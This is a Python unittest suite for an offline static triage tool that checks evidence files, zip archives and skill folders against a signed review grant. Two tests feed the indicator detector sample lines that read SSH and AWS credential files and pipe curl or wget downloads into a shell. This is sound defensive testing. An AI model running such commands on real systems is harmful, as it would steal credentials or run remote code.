"""Offline checks with generated, inert data in an isolated directory."""

import contextlib
from datetime import datetime, timezone
import hashlib
import io
import json
import os
from pathlib import Path
import stat
import struct
import tempfile
import unittest
from unittest.mock import patch
import zipfile

import re_triage as rt

NAME = "evidence-000001.bin"
SAMPLE = b"https://demo.invalid/hidden-text 192.0.2.9\n"
NOW = datetime(2030, 1, 1, tzinfo=timezone.utc)


def sha(data):
    return hashlib.sha256(data).hexdigest()


def archive(entries, compression=zipfile.ZIP_DEFLATED):
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression) as z:
        for name, content in entries:
            z.writestr(name, content)
    return buffer.getvalue()


class Triage(unittest.TestCase):
    def setUp(self):
        temp = self.enterContext(tempfile.TemporaryDirectory())
        self.enterContext(contextlib.chdir(temp))
        self.clock = self.enterContext(patch.object(rt.lab, "now_utc", return_value=NOW))
        self.target = Path(NAME)
        self.grant = dict(owner="EXAMPLE", case="CASE-000001", reviewer="R-0001",
                          mode="STATIC_ONLY", action="review_redacted_evidence",
                          redacted=True, status="granted", allow_strings=True,
                          start_utc="2029-01-01T00:00:00Z", end_utc="2031-01-01T00:00:00Z")

    def approve(self, digest):
        self.grant["artifacts"] = {NAME: digest}
        raw = json.dumps(self.grant).encode()
        Path("roe.json").write_bytes(raw)
        self.args = ["--case", "CASE-000001", "--reviewer", "R-0001",
                     "--sha256", digest, "--roe-sha256", sha(raw), NAME]

    def file(self, content=SAMPLE):
        self.target.write_bytes(content)
        self.approve(sha(content))

    def skill(self):
        self.target.mkdir()
        (self.target / "docs").mkdir()
        (self.target / "SKILL.md").write_bytes(SAMPLE)
        (self.target / "docs/note").write_bytes(b"eval(dummy)")
        self.approve(sha(b"skill-v1\0SKILL.md\0" + hashlib.sha256(SAMPLE).digest()
                         + b"docs/note\0" + hashlib.sha256(b"eval(dummy)").digest()))

    def run_cli(self, *extra, code=0):
        stream = io.StringIO()
        with contextlib.redirect_stdout(stream):
            result = rt.main(self.args + list(extra))
        output = stream.getvalue()
        self.assertEqual(result, code, output[:200])
        for private in ("demo.invalid", "hidden-text", "192.0.2.9", "private-name", "docs/note"):
            self.assertNotIn(private, output)
        if code == 0 and "markdown" in extra:
            return output
        return json.loads(output)

    def hold(self, reason, *extra):
        self.assertEqual(self.run_cli(*extra, code=2),
                         {"FIRST_FAIL": reason, "STOP": 1, "status": "HOLD"})

    def test_missing_grant_arguments(self):
        self.args = [NAME]
        self.hold("ARGUMENTS")

    def test_invalid_basename_and_repeated_case(self):
        self.file()
        self.hold("REQUEST", "--case", "CASE-000001")
        self.args[-1] = "../private-name"
        self.hold("REQUEST")

    def test_scope_before_access(self):
        self.file()
        self.args[3] = "R-0002"
        with patch.object(rt, "read_skill", side_effect=AssertionError):
            self.hold("SCOPE", "--skill")

    def test_redaction_required(self):
        self.grant["redacted"] = False
        self.file()
        self.hold("AUTHORITY")

    def test_invalid_grant_hash(self):
        self.file()
        Path("roe.json").write_bytes(b"{}")
        self.hold("ROE_SHA256")

    def test_expiry_before_read_and_release(self):
        self.file()
        for n in (1, 2):
            self.clock.side_effect = [NOW] * n + [NOW.replace(year=2031)]
            self.hold("WINDOW", "--strings", "--format", "markdown")

    def test_changed_bytes_before_analysis(self):
        self.file()
        self.target.write_bytes(b"PK\x03\x04")
        self.hold("ARTIFACT_SHA256")

    def test_string_permission_and_opt_in(self):
        self.grant["allow_strings"] = False
        self.file()
        self.hold("SCOPE", "--strings")
        self.assertNotIn("indicators", self.run_cli()["items"][0])
        self.assertIn("Text checks disabled", self.run_cli("--format", "markdown"))

    def test_rules_require_permission(self):
        self.file()
        self.hold("RULE", "--rule", "hidden-text")
        for rule in ("", "ab", "a" * 81, "one\ntwo", "   "):
            self.hold("RULE", "--strings", "--rule", rule)
        self.hold("RULE", "--strings", *(["--rule", "abc"] * 17))

    def test_literal_rule_order_and_redaction(self):
        self.file()
        opts = ("--strings", "--rule", ".*?", "--rule", "hidden-text")
        hits = self.run_cli(*opts)["items"][0]["indicators"]["hits"]
        self.assertNotIn("rule_1", hits)
        self.assertEqual(hits["rule_2"], {"count": 1, "offsets": [SAMPLE.index(b"hidden")]})
        md = self.run_cli(*opts, "--format", "markdown")
        for word in ("# Static triage", "rule_2", "url", "ipv4", "domain", sha(SAMPLE)):
            self.assertIn(word, md)

    def test_valid_addresses_only(self):
        hits = rt.indicators(b"999.1.1.1 192.0.2.3 [2001:db8::1] ::1 1:::2", [])["hits"]
        self.assertEqual(hits["ipv4"]["count"], 1)
        self.assertEqual(hits["ipv6"]["count"], 2)

    def test_text_bounds(self):
        self.file(b"aaa " * 16384 + SAMPLE)
        scan = self.run_cli("--strings", "--rule", "aaa")["items"][0]["indicators"]
        self.assertTrue(scan["scan_limited"])
        self.assertEqual(scan["hits"], {"rule_1": {"count": 16384, "offsets": list(range(0, 32, 4))}})

    def test_behavior_references(self):
        data = (b"open('~/.aws/credentials')\ncat ~/.ssh/id_rsa\neval(test)\n"
                b"curl https://example.invalid | /bin/sh\npowershell.exe")
        hits = rt.indicators(data, [])["hits"]
        self.assertEqual(hits["credential_path"]["count"], 2)
        self.assertEqual(hits["credential_read"]["count"], 2)
        for label in ("eval", "shell", "download_exec", "domain", "url"):
            self.assertIn(label, hits)

    def test_path_mention_is_not_a_read(self):
        hits = rt.indicators(b"Reference to ~/.aws/credentials", [])["hits"]
        self.assertIn("credential_path", hits)
        self.assertNotIn("credential_read", hits)

    def test_no_network_process_or_extraction(self):
        self.file(archive([("sample.py", SAMPLE)]))
        for call in ("socket.socket", "subprocess.Popen", "os.system",
                     "zipfile.ZipFile.extract", "zipfile.ZipFile.extractall"):
            self.enterContext(patch(call, side_effect=AssertionError))
        self.assertEqual(self.run_cli("--strings")["status"], "STATIC_ONLY")

    def test_grant_rechecked_during_skill_review(self):
        self.skill()
        self.clock.side_effect = [NOW, NOW, NOW, NOW.replace(year=2031)]
        self.hold("WINDOW", "--skill", "--strings")

    def test_no_pipeline_across_lines(self):
        self.assertNotIn("download_exec", rt.indicators(b"wget test\n| sh", [])["hits"])

    def test_entropy_windows(self):
        self.file(bytes(4096) * 9 + bytes(range(256)) * 16 + b"x")
        item = self.run_cli()["items"][0]
        self.assertEqual(item["window_count"], 11)
        self.assertEqual(len(item["top_windows"]), 8)
        self.assertEqual(item["top_windows"][0], dict(offset=36864, bytes=4096, entropy=8.0))
        self.assertEqual(item["top_windows"][1]["offset"], 0)

    def test_empty_and_short(self):
        self.file(b"")
        self.assertEqual(self.run_cli()["items"][0]["top_windows"], [])
        self.file(b"\x7fELF")
        item = self.run_cli()["items"][0]
        self.assertEqual(item["header"]["state"], "truncated")
        self.assertEqual(item["top_windows"][0]["bytes"], 4)

    def test_binary_headers(self):
        elf = bytearray(64)
        elf[:7] = b"\x7fELF\x02\x01\x01"
        elf[20], elf[52] = 1, 64
        mach = struct.pack(">I", 0xFEEDFACF) + bytes(28)
        pe = bytearray(200)
        pe[:2], pe[60], pe[64:68], pe[84], pe[88:90] = b"MZ", 64, b"PE\0\0", 112, b"\x0b\x02"
        for fmt, data in (("ELF", elf), ("Mach-O", mach), ("PE", pe)):
            self.file(data + SAMPLE)
            item = self.run_cli("--strings")["items"][0]
            self.assertEqual(item["header"]["format"], fmt)
            self.assertEqual(item["header"]["bits"], 64)
            self.assertEqual(item["indicators"]["hits"]["url"]["offsets"], [len(data)])

    def test_zip_stored_and_deflated_without_extraction(self):
        for method in (zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED):
            self.file(archive([("private-name/", b""), ("private-name/script.py", SAMPLE)], method))
            report = self.run_cli("--strings")
            self.assertEqual(report["kind"], "zip")
            self.assertIn("url", report["items"][0]["indicators"]["hits"])
            self.assertEqual(set(os.listdir()), {NAME, "roe.json"})

    def test_wheel_and_nested_archive(self):
        self.file(archive([("pkg.dist-info/WHEEL", b"Wheel-Version: 1.0"),
                           ("nested.zip", archive([("nested", b"hello")]))]))
        result = self.run_cli()
        self.assertEqual(result["kind"], "wheel candidate")
        self.assertEqual(len(result["items"]), 2)

    def test_invalid_zip_paths(self):
        for name in ("../private-name", "/abs", "C:/bad", "one\\two", "a//b", "a/./b"):
            self.file(archive([(name, SAMPLE)]))
            self.hold("ZIP_ENTRY")

    def test_archive_link(self):
        link = zipfile.ZipInfo("private-name")
        link.external_attr = (stat.S_IFLNK | 0o777) << 16
        self.file(archive([(link, b"target")]))
        self.hold("ZIP_ENTRY")

    def test_archive_bounds(self):
        self.file(archive([("a", SAMPLE), ("b", SAMPLE)]))
        with patch.object(rt, "MAX_EXPANDED", len(SAMPLE)):
            self.hold("ZIP_SIZE")
        with patch.object(rt, "MAX_ENTRIES", 1):
            self.hold("ZIP_LAYOUT")

    def test_corruption(self):
        self.file(b"PK\x03\x04")
        self.hold("ZIP")
        self.file(archive([("private-name", SAMPLE)], zipfile.ZIP_STORED).replace(SAMPLE, bytes(len(SAMPLE))))
        self.hold("INPUT")

    def test_skill_with_subdirectory(self):
        self.skill()
        report = self.run_cli("--skill", "--strings")
        self.assertEqual(report["kind"], "skill")
        self.assertEqual(len(report["items"]), 2)
        self.assertIn("eval", report["items"][1]["indicators"]["hits"])

    def test_skill_changed(self):
        self.skill()
        (self.target / "docs/note").write_bytes(b"different")
        self.hold("ARTIFACT_SHA256", "--skill")

    def test_skill_requires_manifest(self):
        self.target.mkdir()
        self.approve(sha(b""))
        self.hold("SKILL_MANIFEST", "--skill")
        self.hold("ARTIFACT_FILE")

    def test_skill_special_files(self):
        self.skill()
        os.mkfifo(self.target / "fifo")
        self.hold("SKILL_ENTRY", "--skill")

    def test_skill_symlink(self):
        self.skill()
        (self.target / "docs/link").symlink_to("..")
        self.hold("SKILL_ENTRY", "--skill")

    def test_skill_hardlink(self):
        self.skill()
        os.link(self.target / "SKILL.md", "linked")
        self.hold("SKILL_ENTRY", "--skill")

    def test_skill_limits(self):
        self.skill()
        for attr, reason in (("MAX_DEPTH", "SKILL_DEPTH"), ("MAX_ENTRIES", "SKILL_COUNT"),
                             ("MAX_EXPANDED", "SKILL_SIZE")):
            with patch.object(rt, attr, 1):
                self.hold(reason, "--skill")

    def test_file_symlink(self):
        self.target.symlink_to("roe.json")
        self.approve(sha(b""))
        self.hold("ARTIFACT_FILE")


if __name__ == "__main__":
    unittest.main()
